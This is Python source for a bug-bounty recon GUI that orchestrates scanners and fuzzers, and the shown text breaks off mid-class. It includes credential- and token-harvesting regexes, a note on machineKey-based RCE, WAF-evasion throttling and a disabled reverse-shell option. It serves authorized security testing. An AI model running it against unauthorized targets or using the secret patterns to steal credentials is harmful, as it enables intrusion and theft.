#!/usr/bin/env python3
"""
GhostRecon
----------
@TitoSantana00's consolidated recon GUI (merge of recon_gui.py + SantanaScanner.py).

Pipeline:
    Subdomains -> Live Hosts (httpx) -> Ports / Vulns (nuclei) / URLs -> gf patterns
                                     -> Dir busting (dirb + ffuf, merged)

Each stage writes persistent results to:  results/<target>/<timestamp>/<tool>.txt
and can pull its input from the previous stage.
"""

import tkinter as tk
from tkinter import ttk, filedialog, messagebox
import subprocess
import os
import re
import threading
import shutil
import datetime
import glob
import tempfile
import json
import queue
import random
import string
import time
import shlex
import socket
import sqlite3
import ipaddress
import hashlib
import zipfile
import tarfile
import gzip
import bz2
import lzma
from urllib.parse import urlsplit, parse_qsl, quote, urlencode

try:
    import pyfiglet
    print(pyfiglet.figlet_format("GhostRecon"))
    print("           by @TitoSantana00\n")
except Exception:
    print("=== GhostRecon by @TitoSantana00 ===")


# --------------------------------------------------------------------------- #
# Validation helpers
# --------------------------------------------------------------------------- #
DOMAIN_RE = re.compile(
    r'^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)'
    r'(?:\.[A-Za-z0-9-]{1,63})+$'
)
HOST_RE = re.compile(
    # Allow leading underscore labels (CT surfaces names like _mta-sts, _dmarc)
    r'^(?=.{1,253}$)(?!-)[A-Za-z0-9_-]{1,63}(?<!-)'
    r'(?:\.[A-Za-z0-9_-]{1,63})*$'
)
IP_RE = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
URL_RE = re.compile(r'^(https?://)?[A-Za-z0-9.-]+(:\d+)?(/\S*)?$')


def is_domain(value):
    return bool(DOMAIN_RE.match(value))


def is_host(value):
    return bool(HOST_RE.match(value) or IP_RE.match(value))


def is_url(value):
    return bool(URL_RE.match(value))


def in_domain(name, domain):
    """True if `name` is `domain` itself or a subdomain of it. A bare
    endswith() would also let notexample.com through for example.com."""
    name, domain = name.lower().rstrip("."), domain.lower().rstrip(".")
    return name == domain or name.endswith("." + domain)


def sanitize_for_path(value):
    return re.sub(r'[^A-Za-z0-9._-]', '_', value).strip('_') or "target"


ANSI_RE = re.compile(r'\x1b\[[0-9;?]*[A-Za-z]')
FFUF_NUM_RE = re.compile(r'^[0-9][0-9,\- ]*$')   # e.g. "404", "0-100,4242"


def strip_ansi(text):
    return ANSI_RE.sub('', text)


def parse_ranges(value):
    """'200-299,301' -> [(200, 299), (301, 301)]"""
    out = []
    for part in value.replace(" ", "").split(","):
        if not part:
            continue
        lo, _, hi = part.partition("-")
        out.append((int(lo), int(hi or lo)))
    return out


def in_ranges(value, ranges):
    return any(lo <= value <= hi for lo, hi in ranges)


FFUF_DEFAULT_MC = "200-299,301,302,307,401,403,405,500"


# --------------------------------------------------------------------------- #
# Scope parsing (bug-bounty scope files: .txt / .csv / .json)
# --------------------------------------------------------------------------- #
# Asset-type / identifier hints that aren't web targets we can scan.
NON_WEB_HINT = re.compile(
    r'(play\.google|itunes\.apple|apps\.apple|GOOGLE_PLAY|APPLE_STORE|'
    r'ANDROID|IOS|WINDOWS_APP|SOURCE_CODE|CIDR|SMART_CONTRACT|'
    r'TESTFLIGHT|OTHER_?APK|HARDWARE|EXECUTABLE)', re.I)
# App package IDs are reverse-DNS (com.example.app). Nobody names a real
# subdomain "com"/"org"/"net", so a leading one of those with 3+ labels is a
# package id, not a scannable host. (Kept deliberately narrow: "app", "io",
# "dev", "me" etc. ARE common subdomains, so they're not treated as packages.)
PACKAGE_PREFIX = {"com", "org", "net"}
CIDR_RE = re.compile(r'^\d{1,3}(?:\.\d{1,3}){3}/\d{1,2}$')


class _CidrPattern:
    """Scope matcher for an IP range; same .match() interface as a regex."""

    def __init__(self, cidr):
        self.net = ipaddress.ip_network(cidr, strict=False)

    def match(self, host):
        try:
            return ipaddress.ip_address(host) in self.net
        except ValueError:
            return False


def host_from_identifier(value):
    """Reduce a scope identifier to a scannable host/wildcard, or None.

    'https://app.example.com/x' -> 'app.example.com'
    '*.example.com'             -> '*.example.com'
    'com.example.app' (pkg)     -> None (not a web host)
    """
    if not value:
        return None
    v = value.strip().strip('"').strip()
    if not v or " " in v or NON_WEB_HINT.search(v):
        return None
    if CIDR_RE.match(v):   # IP range: kept whole, matched with ipaddress
        try:
            return str(ipaddress.ip_network(v, strict=False))
        except ValueError:
            return None
    v = re.sub(r'^[a-zA-Z][a-zA-Z0-9+.-]*://', '', v)   # strip scheme
    v = v.split("/")[0].split("?")[0]                    # strip path/query
    v = v.rsplit(":", 1)[0] if re.search(r':\d+$', v) else v  # strip :port
    v = v.strip().rstrip(".").lower()
    if v.startswith("*.") and is_domain(v[2:]):
        return v
    labels = v.split(".")
    if len(labels) >= 3 and labels[0] in PACKAGE_PREFIX:
        return None   # reverse-DNS package id (com.example.app), not a host
    if is_host(v) and ("." in v):
        return v
    return None


def scope_pattern(host, subdomains=None):
    """Compile a scope host/wildcard into a regex.

    '*.example.com' matches example.com and every subdomain. A plain host
    ('app.example.com') matches only itself unless subdomains=True: an exact
    scope entry doesn't put dev.app.example.com in scope. Out-of-scope entries
    pass subdomains=True so exclusions stay conservative."""
    if "/" in host:
        return _CidrPattern(host)
    wildcard = host.startswith("*.")
    base = host[2:] if wildcard else host
    if subdomains is None:
        subdomains = wildcard
    prefix = r'(?:[A-Za-z0-9_-]+\.)*' if subdomains else ''
    return re.compile(r'^' + prefix + re.escape(base) + r'$', re.I)


def _rows_from_json(data):
    """Yield (identifier, eligible_bool_or_None) from assorted JSON scope shapes."""
    if isinstance(data, dict):
        # {"in_scope": [...], "out_of_scope": [...]} / include / exclude
        for inc in ("in_scope", "include", "included", "targets", "scope"):
            if isinstance(data.get(inc), list):
                for x in data[inc]:
                    yield from _rows_from_json(x) if isinstance(x, (dict, list)) \
                        else [(x, True)]
        for exc in ("out_of_scope", "exclude", "excluded", "out_scope"):
            if isinstance(data.get(exc), list):
                for x in data[exc]:
                    yield from ((i, False) for i, _ in _rows_from_json(x)) \
                        if isinstance(x, (dict, list)) else [(x, False)]
        # HackerOne structured scope: {"data":[{"attributes":{...}}]}
        if isinstance(data.get("data"), list):
            for x in data["data"]:
                yield from _rows_from_json(x)
        if "attributes" in data and isinstance(data["attributes"], dict):
            data = data["attributes"]
        ident = next((data[k] for k in (
            "asset_identifier", "identifier", "target", "url", "host",
            "domain", "asset", "name") if data.get(k)), None)
        if ident:
            elig = data.get("eligible_for_submission", data.get("in_scope",
                   data.get("eligible", True)))
            yield (ident, bool(elig) if elig is not None else True)
    elif isinstance(data, list):
        for x in data:
            yield from _rows_from_json(x)
    elif isinstance(data, str):
        yield (data, True)


def parse_scope_file(path):
    """Parse a .txt/.csv/.json scope file into a de-duplicated list of entries.

    Returns list of dicts: {"raw", "host", "scope": "in"|"out"}.
    Text rules: '#' comment; leading '!' or '-' marks out-of-scope.
    """
    ext = os.path.splitext(path)[1].lower()
    rows = []   # (raw_identifier, eligible_bool)
    if ext == ".json":
        with open(path, errors="replace") as f:
            rows = list(_rows_from_json(json.load(f)))
    elif ext == ".csv":
        import csv
        id_names = ("identifier", "asset_identifier", "target", "url", "host",
                    "domain", "asset", "name")
        elig_names = ("eligible_for_submission", "in_scope", "eligible", "scope")
        type_names = ("asset_type", "type")
        with open(path, newline="", errors="replace") as f:
            reader = csv.reader(f)
            first = next(reader, [])
            # csv.Sniffer().has_header() misses HackerOne exports (it said
            # False for identifier,asset_type,eligible_for_submission), which
            # silently dropped the eligibility column and put out-of-scope
            # assets IN scope. A header is a first row naming a known column.
            header = [h.strip().lower() for h in first]
            has_header = any(h in id_names + elig_names + type_names for h in header)
            id_col = next((i for i, h in enumerate(header) if h in id_names), 0)
            elig_col = next((i for i, h in enumerate(header) if h in elig_names), None)
            type_col = next((i for i, h in enumerate(header) if h in type_names), None)
            body = list(reader) if has_header else [first] + list(reader)
            for parts in body:
                if not parts or not parts[id_col if id_col < len(parts) else 0].strip():
                    continue
                raw = parts[id_col if id_col < len(parts) else 0]
                # asset_type SOURCE_CODE / GOOGLE_PLAY_APP_ID etc.: not a web
                # host even when the identifier looks like one (github.com/org)
                if type_col is not None and type_col < len(parts) \
                        and NON_WEB_HINT.search(parts[type_col]) \
                        and not CIDR_RE.match(raw.strip()):
                    continue
                elig = True
                if elig_col is not None and elig_col < len(parts):
                    elig = str(parts[elig_col]).strip().lower() not in (
                        "false", "no", "0", "out", "out_of_scope", "")
                rows.append((raw, elig))
    else:   # treat everything else as plain text
        with open(path, errors="replace") as f:
            for ln in f:
                ln = ln.strip()
                if not ln or ln.startswith("#"):
                    continue
                out = ln[0] in "!-"
                rows.append((ln.lstrip("!- ").strip(), not out))

    entries, seen = [], set()
    for raw, elig in rows:
        host = host_from_identifier(raw)
        if not host or host in seen:
            continue
        seen.add(host)
        entries.append({"raw": raw.strip(), "host": host,
                        "scope": "in" if elig else "out"})
    return entries


# --------------------------------------------------------------------------- #
# Directory busting: wordlists + throttle presets
# --------------------------------------------------------------------------- #
# dirb's own standard list.
DIRB_WORDLIST = "/usr/share/dirb/wordlists/common.txt"
# ffuf: first one that exists wins. raft-medium-directories is the usual
# best-balance pick (~30k entries, built from real-world crawl data).
FFUF_WORDLISTS = [
    "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
    "/usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt",
    "/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
    DIRB_WORDLIST,
]
# name -> (threads, max requests/sec (0 = unlimited), random jitter)
THROTTLE_PRESETS = {
    "Aggressive (no limit)": (40, 0, False),
    "Normal": (20, 50, False),
    "Polite": (5, 10, False),
    "Stealth (WAF-safe)": (1, 2, True),
}
BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")


# --------------------------------------------------------------------------- #
# Interesting files in discovered URLs (stage 3): leaked Office docs, Outlook
# messages, PDFs, backups, dumps, archives. Editable on the URLs page.
# --------------------------------------------------------------------------- #
DEFAULT_FILE_EXTS = (
    "pdf,doc,docx,docm,xls,xlsx,xlsm,csv,ppt,pptx,odt,ods,odp,rtf,"
    "msg,eml,pst,ost,vcf,"
    "zip,rar,7z,tar,gz,tgz,tar.gz,"
    "bak,old,backup,sql,db,sqlite,mdb,"
    "json,log,conf,config,ini,env,cfg,"
    "key,pem,ppk,p12,pfx,kdbx"
)


KATANA_MEDIA_EXTS = ("png,jpg,jpeg,gif,svg,ico,webp,bmp,tif,tiff,css,woff,woff2,"
                     "ttf,eot,otf,mp3,mp4,m4a,m4v,avi,mov,mkv,webm,wav,ogg,flv")


def parse_file_exts(text):
    """'pdf, .DOCX  msg' -> ['tar.gz', 'docx', 'msg', 'pdf'] (longest first, so
    'tar.gz' wins over 'gz')."""
    exts = {e.strip().lstrip(".").lower() for e in re.split(r"[,\s]+", text or "")}
    exts.discard("")
    return sorted(exts, key=lambda e: (-len(e), e))


def match_file_ext(url, exts):
    """Return (ext, where) if the URL's path -- or a query value such as
    download.php?file=report.pdf -- ends in one of `exts`; else None."""
    try:
        parts = urlsplit(url)
    except ValueError:
        return None
    path = parts.path.lower().rstrip("/")
    for ext in exts:
        if path.endswith("." + ext):
            return ext, "path"
    for _k, v in parse_qsl(parts.query, keep_blank_values=False):
        v = v.lower().split("#")[0].rstrip("/")
        for ext in exts:
            if v.endswith("." + ext):
                return ext, "query"
    return None


# --------------------------------------------------------------------------- #
# JavaScript analysis: pull endpoints + secrets out of .js source (no deps, so
# it works without jsluice; jsluice is used too when present for richer results)
# --------------------------------------------------------------------------- #
JS_URL_RE = re.compile(r'''https?://[^\s'"`<>()]{3,}''')
JS_PATH_RE = re.compile(r'''['"`](/[A-Za-z0-9_./~-][^\s'"`<>]{1,120})['"`]''')
JS_APICALL_RE = re.compile(
    r'''(?:fetch|axios|\.(?:get|post|put|delete|patch|ajax|open))\s*\(\s*'''
    r'''['"`]([^'"`]{2,160})['"`]''', re.I)
# (label, regex) -- secret-ish tokens worth a manual look.
JS_SECRET_PATTERNS = [
    ("google_api_key", re.compile(r'AIza[0-9A-Za-z_\-]{35}')),
    ("aws_access_key", re.compile(r'A(?:KIA|SIA|GPA|IDA|ROA)[0-9A-Z]{16}')),
    ("slack_token", re.compile(r'xox[baprs]-[0-9A-Za-z-]{10,48}')),
    ("slack_webhook", re.compile(r'https://hooks\.slack\.com/services/[A-Za-z0-9/+]{20,}')),
    ("stripe_key", re.compile(r'[sr]k_live_[0-9A-Za-z]{20,40}')),
    ("github_token", re.compile(r'gh[pousr]_[0-9A-Za-z]{30,}')),
    ("google_oauth", re.compile(r'ya29\.[0-9A-Za-z_\-]{20,}')),
    ("jwt", re.compile(r'eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}')),
    ("firebase_db", re.compile(r'[a-z0-9.-]+\.firebaseio\.com')),
    ("private_key", re.compile(r'-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----')),
    ("authorization", re.compile(r'[Aa]uthorization["\']?\s*[:=]\s*["\']?'
                                 r'(?:Bearer|Basic)\s+[A-Za-z0-9._\-+/=]{10,}')),
    ("generic_secret", re.compile(
        r'(?i)(?:api[_-]?key|apikey|secret|client[_-]?secret|access[_-]?token|'
        r'auth[_-]?token|password|passwd)["\']?\s*[:=]\s*["\']([^"\'\s]{8,64})["\']')),
]
# Things that look like secrets but aren't worth reporting.
JS_SECRET_IGNORE = re.compile(r'(?i)(example|xxxx|your[_-]?|placeholder|null|undefined|'
                              r'process\.env|import\.meta|\{\{|\}\})')


def extract_js_endpoints(text):
    found = set()
    for m in JS_URL_RE.finditer(text):
        found.add(m.group(0).rstrip('\\'))
    for m in JS_PATH_RE.finditer(text):
        p = m.group(1)
        if not re.fullmatch(r'/[\d.]+', p):          # skip bare "/1.2"
            found.add(p)
    for m in JS_APICALL_RE.finditer(text):
        found.add(m.group(1))
    # drop obvious noise: css/image data and single-segment junk
    return sorted(e for e in found
                  if not e.lower().startswith(("data:", "blob:"))
                  and len(e) <= 200)


def beautify_js(code):
    """Reformat minified JS into readable, indented multi-line code.

    Returns (text, method). Prefers the pure-Python jsbeautifier library (no
    Node needed); falls back to the js-beautify CLI; else returns code as-is.
    Note: this reflows whitespace/statements -- it does NOT rename mangled
    variables (true de-obfuscation needs heavier, Node-based tooling).
    """
    if not code or not code.strip():
        return code, "none"
    try:
        import jsbeautifier
        opts = jsbeautifier.default_options()
        opts.indent_size = 2
        opts.max_preserve_newlines = 2
        return jsbeautifier.beautify(code, opts), "jsbeautifier"
    except ImportError:
        pass
    except Exception:
        return code, "error"
    exe = shutil.which("js-beautify")
    if exe:
        try:
            r = subprocess.run([exe, "-"], input=code, capture_output=True,
                               text=True, timeout=40)
            if r.returncode == 0 and r.stdout.strip():
                return r.stdout, "js-beautify cli"
        except (subprocess.SubprocessError, OSError):
            pass
    return code, "none"


def extract_js_secrets(text):
    out = []
    seen = set()
    for label, rx in JS_SECRET_PATTERNS:
        for m in rx.finditer(text):
            hit = m.group(0)
            if JS_SECRET_IGNORE.search(hit):
                continue
            key = (label, hit)
            if key in seen:
                continue
            seen.add(key)
            out.append((label, hit.strip()))
    return out


# --------------------------------------------------------------------------- #
# File analysis: what's worth a look in `strings` output from downloaded files
# (DLLs, configs, backups). Run over the whole text, not per line, so a
# multi-million-line dump stays fast. JS_SECRET_PATTERNS are reused on top.
# --------------------------------------------------------------------------- #
FILE_INTEREST_PATTERNS = [
    # ASP.NET machineKey in a web.config -> forge ViewState (deserialization RCE)
    ("aspnet_machinekey", re.compile(
        r'(?i)<machineKey\b[^>]*(?:validationKey|decryptionKey)\s*=\s*"[0-9A-F]{16,}[^>]*')),
    ("connection_string", re.compile(
        r'(?i)(?:data source|server|host|address)\s*=\s*[^;"\'<>\n]+;[^\n"\'<>]*?'
        r'(?:password|pwd)\s*=\s*[^;"\'<>\n]+')),
    ("creds_in_url", re.compile(
        r'(?i)\b[a-z][a-z0-9+.-]{1,15}://[^/\s:@"\'<>]+:[^/\s@"\'<>]+@[^\s"\'<>]+')),
    # <add key="DbPassword" value="..."/> (appSettings style)
    ("config_secret", re.compile(
        r'(?i)key\s*=\s*"[^"\n]*(?:passw|pwd|secret|token|api_?key|credential|'
        r'connection)[^"\n]*"\s+value\s*=\s*"[^"\n]+"')),
    ("password_assignment", re.compile(
        r'(?i)\b(?:password|passwd|pwd|pass|secret|api[_-]?key|token)["\']?\s*[=:]\s*'
        r'["\']?[^\s"\';<>,{}]{4,}')),
    ("password_hash", re.compile(r'\$(?:2[aby]|1|5|6|apr1)\$[^\s"\'<>:]{8,}')),
    ("url", re.compile(
        r'(?i)\b(?:https?|ftps?|sftp|ldaps?|smb|jdbc:[a-z0-9]+|mongodb(?:\+srv)?|mysql|'
        r'postgres(?:ql)?|redis|amqps?)://[^\s"\'<>]{3,}')),
    ("email", re.compile(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b')),
    ("internal_host", re.compile(
        r'(?i)\b[a-z0-9][a-z0-9-]*(?:\.[a-z0-9-]+)*\.(?:local|internal|corp|lan|intra|'
        r'intranet|private)\b')),
    ("unc_path", re.compile(r'\\\\[A-Za-z0-9._$-]+\\[^"\'<>|*?\n]{2,}')),
    # PDB / dev paths leak usernames and internal layout
    ("windows_path", re.compile(r'\b[A-Za-z]:\\[^"\'<>|*?\n]{3,}')),
    ("unix_path", re.compile(
        r'(?<![\w.])/(?:home|root|etc|var|opt|srv|usr/local|mnt)/[^\s"\'<>:;,]+')),
]
FILE_IP_RE = re.compile(r'(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?![\d.])')
# Lines that merely mention a credential-ish word; only reported when nothing
# more specific matched on the same line (it's the noisy catch-all).
FILE_KEYWORD_RE = re.compile(
    r'(?i)passw(?:or)?d|secret|credential|api[_-]?key|access[_-]?key|private[_-]?key|'
    r'\btoken\b|connectionstring|BEGIN CERTIFICATE')
# Leading bytes of formats `strings` can't see into (compressed containers).
ARCHIVE_MAGIC = ((0, b"PK\x03\x04"), (0, b"\x1f\x8b"), (0, b"BZh"),
                 (0, b"\xfd7zXZ\x00"), (0, b"7z\xbc\xaf\x27\x1c"), (0, b"Rar!\x1a\x07"),
                 (0, b"MSCF"), (257, b"ustar"))


def analyze_strings(text, custom=None):
    """Categorised findings in extracted strings: [(label, hit)], de-duplicated,
    in FILE_INTEREST_PATTERNS order. `custom` is an optional compiled regex."""
    out, seen, strong_lines = [], set(), set()
    on_line = {}   # line start -> hits there, to drop a hit inside a bigger one

    def add(label, hit, pos):
        hit = hit.strip()[:300]
        line = text.rfind("\n", 0, pos)
        strong_lines.add(line)
        if not hit or (label, hit) in seen:
            return
        # Password=x inside a connection string already shown: skip the echo
        if label != "custom_regex" and any(hit in h for h in on_line.get(line, ())):
            return
        seen.add((label, hit))
        out.append((label, hit))
        if label != "custom_regex":
            on_line.setdefault(line, []).append(hit)

    if custom:
        for m in custom.finditer(text):
            s, e = text.rfind("\n", 0, m.start()) + 1, text.find("\n", m.end())
            add("custom_regex", text[s:e if e != -1 else None], m.start())
    for label, rx in JS_SECRET_PATTERNS:
        if label == "generic_secret":        # covered by password_assignment
            continue
        for m in rx.finditer(text):
            if not JS_SECRET_IGNORE.search(m.group(0)):
                add(label, m.group(0), m.start())
    for label, rx in FILE_INTEREST_PATTERNS:
        for m in rx.finditer(text):
            add(label, m.group(0), m.start())
    for m in FILE_IP_RE.finditer(text):
        ip = m.group(0)
        try:
            addr = ipaddress.ip_address(ip)
        except ValueError:
            continue
        before = text[max(0, m.start() - 9):m.start()].lower()
        # .NET assemblies are full of "Version=4.0.0.0": not addresses
        if addr.is_loopback or addr.is_unspecified or ip.endswith(".0.0") \
                or "version" in before or before.endswith("v"):
            continue
        add("ip_address", f"{ip}{'  (private)' if addr.is_private else ''}", m.start())
    for m in FILE_KEYWORD_RE.finditer(text):
        s = text.rfind("\n", 0, m.start())
        if s in strong_lines:
            continue
        e = text.find("\n", m.end())
        line = text[s + 1:e if e != -1 else None].strip()[:200]
        if line and ("keyword", line) not in seen:
            seen.add(("keyword", line))
            out.append(("keyword", line))
        strong_lines.add(s)   # one keyword entry per line
    return out


# --------------------------------------------------------------------------- #
# Global request options (proxy / headers / rate) -- how each tool spells them.
# Tools absent from a table simply don't get that option injected.
# --------------------------------------------------------------------------- #
# Proxy flag per tool (value is the proxy URL).
PROXY_FLAG = {
    "httpx": "-http-proxy", "katana": "-proxy", "nuclei": "-proxy",
    "dnsx": "-proxy", "naabu": "-proxy", "ffuf": "-x",
    "wpscan": "--proxy", "nikto": "-useproxy",
    "sqlmap": "--proxy", "dalfox": "--proxy", "crlfuzz": "-x",
}
# These only speak SOCKS5: an http:// (Burp) proxy makes dnsx exit with
# "unknown scheme: http" and makes naabu silently report zero open ports, so
# they only get the proxy when it is a socks5 one. naabu wants bare host:port.
SOCKS_ONLY = {"dnsx", "naabu"}
# kiterunner (kr) has no proxy option at all.
# Requests/sec cap per tool (0/unset = no cap). ffuf/dirb carry their own in the
# Dir Busting page, so they're injected there, not globally.
RATE_FLAG = {
    "httpx": "-rate-limit", "nuclei": "-rate-limit",
    "katana": "-rate-limit", "naabu": "-rate",
}
# How a tool accepts custom headers:
#   "-H"/"-Add-header" -> repeat the flag once per "Name: Value"
#   "join"             -> one flag, headers joined by "; " (wpscan)
#   "nl"               -> one flag, headers joined by newlines (arjun)
HEADER_STYLE = {
    "httpx": ("-H", "repeat"), "katana": ("-H", "repeat"),
    "nuclei": ("-H", "repeat"), "ffuf": ("-H", "repeat"),
    "dirb": ("-H", "repeat"), "nikto": ("-Add-header", "repeat"),
    "wpscan": ("--headers", "join"), "arjun": ("--headers", "nl"),
    "kr": ("-H", "repeat"),
    "sqlmap": ("-H", "repeat"), "dalfox": ("-H", "repeat"),
    "crlfuzz": ("-H", "repeat"),
}
DEFAULT_SETTINGS = {
    "proxy_on": False, "proxy_url": "http://127.0.0.1:8080",
    "headers": [], "cookie": "",
    "bb_on": False, "bb_header": "X-Bug-Bounty", "bb_value": "",
    "rate": 0,            # global requests/sec cap (0 = unlimited)
    "browser_ua": False,  # send a real-browser User-Agent everywhere
    # Out-of-band / OAST testing
    "oob_server": "",     # self-hosted interactsh server (nuclei -iserver)
    "oob_token": "",      # interactsh auth token (nuclei -itoken)
    "oob_host": "",       # a callback host/payload domain for manual use / Collaborator
    "oob_disable": False, # disable OAST entirely (nuclei -ni) when a program forbids it
    # Active Testing: LFImap must never reach out-of-band unless explicitly allowed
    "lfi_allow_callbacks": False,  # permit LFImap RFI / reverse-shell / --callback vectors
    # API keys for passive subdomain sources (sent only to their own service)
    "shodan_api_key": "",
    "virustotal_api_key": "",
    "otx_api_key": "",     # AlienVault OTX (anonymous access is now rate-limited)
}

# Install one-liner for Python git-clone tools: clone into a shared dir + venv,
# then drop a PATH wrapper in ~/.local/bin so shutil.which() can find them.
GR_PYTOOL_INSTALL = (
    'GRT="$HOME/.local/share/ghostrecon-tools"; '
    'mkdir -p "$GRT" "$HOME/.local/bin"; '
    'test -d "$GRT/{name}" || git clone --depth 1 {repo} "$GRT/{name}"; '
    'test -d "$GRT/.venv" || python3 -m venv "$GRT/.venv"; '
    '"$GRT/.venv/bin/pip" install -q {deps}; '
    "printf '#!/bin/sh\\nexec \"%s\" \"%s\" \"$@\"\\n' "
    '"$GRT/.venv/bin/python" "$GRT/{entry}" > "$HOME/.local/bin/{cmd}"; '
    'chmod +x "$HOME/.local/bin/{cmd}"'
)
# trufflehog can't `go install` (replace directives) -> fetch the release binary.
GR_TRUFFLEHOG_INSTALL = (
    'mkdir -p "$HOME/.local/bin"; '
    'ARCH=$(uname -m | sed "s/aarch64/arm64/;s/x86_64/amd64/"); '
    'URL=$(curl -s https://api.github.com/repos/trufflesecurity/trufflehog/releases/latest '
    '| grep -o "https://[^\\"]*linux_${ARCH}.tar.gz" | head -1); '
    'curl -sSL -o /tmp/gr_th.tgz "$URL"; '
    'tar -xzf /tmp/gr_th.tgz -C "$HOME/.local/bin" trufflehog; '
    'chmod +x "$HOME/.local/bin/trufflehog"; rm -f /tmp/gr_th.tgz'
)


# --------------------------------------------------------------------------- #
# Themes
# --------------------------------------------------------------------------- #
THEMES = {
    "light": {
        "bg": "#ececec", "fg": "#1a1a1a", "text_bg": "#ffffff",
        "text_fg": "#111111", "entry_fg": "#111111", "accent": "#0056b3",
        "tab_bg": "#cfcfcf", "tab_fg": "#333333",
    },
    "dark": {
        "bg": "#1e1e1e", "fg": "#e6e6e6", "text_bg": "#0d1117",
        "text_fg": "#39ff6a", "entry_fg": "#e6e6e6", "accent": "#2ea043",
        "tab_bg": "#2b2b2b", "tab_fg": "#cccccc",
    },
}


def make_ghost_icon(master, n=64):
    """Draw a small ghost as a PhotoImage (no image file needed).

    Shape: round head, straight sides, three scalloped tails, two eyes.
    A dark outline keeps it visible on both light and dark panels.
    """
    import math
    BODY, EDGE, EYE = "#eef3fa", "#1b2330", "#1b2330"

    def inside(x, y):                       # x, y normalised to 0..1
        if (x - 0.5) ** 2 + (y - 0.42) ** 2 <= 0.36 ** 2:
            return True                     # head
        if 0.14 <= x <= 0.86 and 0.42 <= y:
            t = (x - 0.14) / 0.72           # three bumps along the hem
            return y <= 0.84 + 0.10 * abs(math.sin(3 * math.pi * t))
        return False

    def eye(x, y):
        return any(((x - cx) / 0.075) ** 2 + ((y - 0.42) / 0.11) ** 2 <= 1
                   for cx in (0.37, 0.63))

    c = lambda i: (i + 0.5) / n
    mask = [[inside(c(i), c(j)) for i in range(n)] for j in range(n)]
    img = tk.PhotoImage(master=master, width=n, height=n)
    for j in range(n):
        row = []
        for i in range(n):
            if not mask[j][i]:
                row.append(None)
                continue
            edge = any(not (0 <= j + dj < n and 0 <= i + di < n
                            and mask[j + dj][i + di])
                       for dj, di in ((-1, 0), (1, 0), (0, -1), (0, 1)))
            row.append(EDGE if edge else EYE if eye(c(i), c(j)) else BODY)
        i = 0                               # write runs of one colour at a time
        while i < n:
            k = i
            while k < n and row[k] == row[i]:
                k += 1
            if row[i]:
                img.put(row[i], to=(i, j, k, j + 1))
            i = k
    return img


class PageHost(ttk.Frame):
    """Shows one page at a time, picked in the sidebar. Has the few
    ttk.Notebook methods the page builders use, so a page is added the same way."""

    def __init__(self, master, on_change=None):
        super().__init__(master)
        self.rowconfigure(0, weight=1)
        self.columnconfigure(0, weight=1)
        self._pages, self._current, self._on_change = {}, None, on_change

    def add(self, child, text):
        self._pages[text] = child

    def tabs(self):
        return list(self._pages)

    def page(self):
        """Frame of the visible page (None before the first select)."""
        return self._pages.get(self._current)

    def select(self, name=None):
        """Current page name, or switch to `name`."""
        if name is None or name == self._current:
            return self._current
        frame = self._pages[name]
        if self._current is not None:
            self._pages[self._current].grid_remove()
        frame.grid(row=0, column=0, sticky="nsew")
        self._current = name
        if self._on_change:
            self._on_change(name)
        return name


class Advanced(ttk.Frame):
    """Foldable section for a page's less-used options, closed by default. Put
    the widgets in `.body` and `track()` them: the heading then says how many
    settings differ from their defaults, so a hidden one can't go unnoticed.
    One per page; _launch folds it when a scan starts."""

    def __init__(self, parent):
        super().__init__(parent)
        parent._gr_advanced = self
        self.columnconfigure(0, weight=1)
        self._tracked = []          # (variables, effective value getter, default)
        self.is_open = False
        self.head = ttk.Button(self, style="Advanced.TButton", command=self.toggle)
        self.head.grid(row=0, column=0, sticky="w")
        self.body = ttk.Frame(self, padding=(18, 2, 0, 2))
        self.body.grid(row=1, column=0, sticky="ew")
        self.body.grid_remove()
        self._refresh()

    def track(self, *items, value=None):
        """Count `items` (variables, or Entry/Combobox widgets) as one setting
        whose current value is the default. `value` returns what the setting
        really does, for when a change to one of the items may have no effect."""
        variables = []
        for item in items:
            if not isinstance(item, tk.Variable):
                var = tk.StringVar(value=item.get())
                item.configure(textvariable=var)
                item = var
            variables.append(item)
        value = value or (lambda: [str(v.get()).strip() for v in variables])
        self._tracked.append((variables, value, value()))   # also keeps them alive
        for v in variables:
            v.trace_add("write", self._refresh)

    def changed(self):
        n = 0
        for _vars, value, default in self._tracked:
            try:
                n += value() != default
            except (tk.TclError, ValueError):    # number box empty or mid-typing
                n += 1
        return n

    def toggle(self):
        self.show(not self.is_open)

    def show(self, is_open=True):
        self.is_open = is_open
        if is_open:
            self.body.grid()
        else:
            self.body.grid_remove()
        self._refresh()

    def _refresh(self, *_):
        n = self.changed()
        self.head.configure(text=("▾" if self.is_open else "▸") + " Advanced"
                                 + (f" ({n} changed)" if n else ""))


class GhostReconGUI:
    # Sidebar: (group, pages). Every page a builder adds must be listed once.
    NAV = (
        ("Project", ("Dashboard", "Scope", "Notes", "Checklist", "One-Stop")),
        ("Recon", ("Subdomains", "Live Hosts", "URLs & Patterns", "Ports", "JS & Secrets",
                   "Takeover", "Vhosts", "API Routes", "Screenshots")),
        ("Discovery", ("Dir Busting", "Parameters", "403 Bypass")),
        ("Vulnerabilities", ("Nuclei", "SSRF", "CORS", "CRLF", "Open Redirect",
                             "SQLi · SQLMap", "LFI · LFImap", "XSS · Dalfox", "WPScan",
                             "Nikto")),
        ("Loot", ("Secrets", "Exposure", "File Analysis")),
    )
    # Extra words the sidebar search knows a page by, besides the text on it
    NAV_WORDS = {
        "Dashboard": "home start overview summary progress runs",
        "Scope": "targets program csv in-scope",
        "Checklist": "todo progress methodology findings",
        "One-Stop": "full pipeline everything automatic",
        "Subdomains": "subfinder subfaster amass crt.sh dns enumeration",
        "Live Hosts": "httpx alive probe titles",
        "URLs & Patterns": "gau katana waybackurls gf uro crawl links",
        "Ports": "naabu nmap services",
